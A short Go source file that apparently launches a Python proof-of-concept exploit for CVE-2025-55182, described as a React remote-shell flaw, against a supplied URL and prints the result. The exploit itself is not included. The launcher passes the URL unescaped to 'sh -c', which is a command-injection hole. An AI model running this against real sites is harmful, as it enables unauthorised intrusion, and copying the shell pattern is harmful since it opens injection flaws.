package main



import (


"os/exec"
"fmt"
)




func cve_2025_55182( url string)  {

//react shell cve

//using python by line cmd to trigger exploit in url


cmd := fmt.Sprintf("python3 pocs/cve_2025_55182.py %s",  url)
 
fmt.Println(cmd)

c := exec.Command("sh",  "-c" ,  cmd) 
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}
  
out_str := string(out)

fmt.Println(out_str)

}





